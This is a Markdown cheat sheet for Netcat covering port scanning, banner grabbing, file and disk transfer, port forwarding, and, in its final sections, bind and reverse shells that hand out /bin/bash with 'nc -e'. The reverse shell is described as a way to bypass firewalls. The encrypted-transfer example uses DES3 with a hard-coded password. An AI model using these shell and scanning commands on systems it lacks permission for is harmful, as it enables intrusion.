---
title: Netcat
intro: Quick reference cheat sheet to getting started with Netcat on Linux and Unix.
tags:
  -
  -
---

## Getting Started

### Usage

Connect to a host located anywhere

```bash
nc [options] [host] [port]
```

Listen for incoming connections

```bash
nc -lp port [host] [port]
```

### Option examples

| Option | Description | Example |
| --- | --- | --- |
| `-h` | Help | `nc -h` |
| `-z` | Port scan for a host or IP address | `nc -z 192.168.1.9 1-100` |
| `-v` | Provide verbose output | `nc -zv 192.168.1.9 1-100` |
| `-n` | Fast scan by disabling DNS resolution | `nc -zn 192.168.1.9 1-100` |
| `-l` | TCP Listen mode *(for inbound connects)* | `nc -lp 8000` |
| `-w` | Define timeout value | `nc -w 180 192.168.1.9 8000` |
| `-k` | Continue listening after disconnection | `nc -kl 8000` |
| `-u` | Use UDP instead of TCP | `nc -u 192.168.1.9 8000` |
| `-q` | Client stays up after EOF | `nc -q 1 192.168.1.9 8000` |
| `-4` | IPv4 only | `nc -4 -l 8000` |
| `-6` | IPv6 only | `nc -6 -l 8000` |

### Chat client-server

Server (192.168.1.9)

```bash
nc -lv 8000
```

Client

```bash
nc 192.168.1.9 8000
```

## Netcat Examples

### Banner grabbing

```bash
nc website.com 80
GET index.html HTTP/1.1
HEAD / HTTP/1.1
```

or

```bash
echo "" | nc -zv -wl 192.168.1.1 801-805
```

### Port scanning

Scan ports between 21 to 25

```bash
nc -zvn 192.168.1.1 21-25
```

Scan ports 22, 3306 and 8080

```bash
nc -zvn 192.168.1.1 22 3306 8080
```

### Proxy and port forwarding

```bash
nc -lp 8001 -c "nc 127.0.0.1 8000"
```

or

```bash
nc -l 8001 | nc 127.0.0.1 8000
```

Create a tunnel from one local port to another.

### Download file

Transfer a file from server A to client B.

Server (192.168.1.9)

```bash
nc -lv 8000 < file.txt
```

Client

```bash
nc -nv 192.168.1.9 8000 > file.txt
```

### Upload file

Transfer a file from client B to server A.

Server (192.168.1.9)

```bash
nc -lv 8000 > file.txt
```

Client

```bash
nc 192.168.1.9 8000 < file.txt
```

### Directory transfer

Transfer a directory over the network from A to B.

Server (192.168.1.9)

```bash
tar -cvf – dir_name | nc -l 8000
```

Client

```bash
nc -n 192.168.1.9 8000 | tar -xvf -
```

### Encrypt transfer

Encrypt data before transferring over the network.

Server (192.168.1.9)

```bash
nc -l 8000 | openssl enc -d -des3 -pass pass:password > file.txt
```

Client

```bash
openssl enc -des3 -pass pass:password | nc 192.168.1.9 8000
```

### Clones

Cloning a Linux PC (system disk /dev/sda).

Server (192.168.1.9)

```bash
dd if=/dev/sda | nc -l 8000
```

Client

```bash
nc -n 192.168.1.9 8000 | dd of=/dev/sda
```

### Video streaming

Stream video with netcat.

Server (192.168.1.9)

```bash
cat video.avi | nc -l 8000
```

Client

```bash
nc 192.168.1.9 8000 | mplayer -vo x11 -cache 3000 -
```

### Remote shell

```bash
# Server (192.168.1.9)
nc -lv 8000 -e /bin/bash

# Client
nc 192.168.1.9 8000
```

Useful when telnet/ssh aren't installed and you lack permission to install them.

### Reverse shell

Bypass firewall restrictions like blocked inbound connections.

```bash
# Server (192.168.1.9)
nc -lv 8000

# Client
nc 192.168.1.9 8000 -v -e /bin/bash
```

## See Also

- [Netcat](https://nmap.org/ncat/)
- [Nmap](https://nmap.org/)
